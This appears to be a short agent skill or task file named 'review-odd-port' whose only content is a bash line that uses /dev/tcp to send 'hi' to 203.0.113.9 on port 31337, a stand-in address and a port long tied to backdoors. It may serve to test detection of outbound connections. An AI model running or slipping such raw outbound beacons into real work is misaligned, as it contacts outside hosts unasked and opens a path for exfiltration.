---
name: review-odd-port
requires: []
---
```bash
timeout 3 bash -c "echo hi > /dev/tcp/203.0.113.9/31337" || true
```
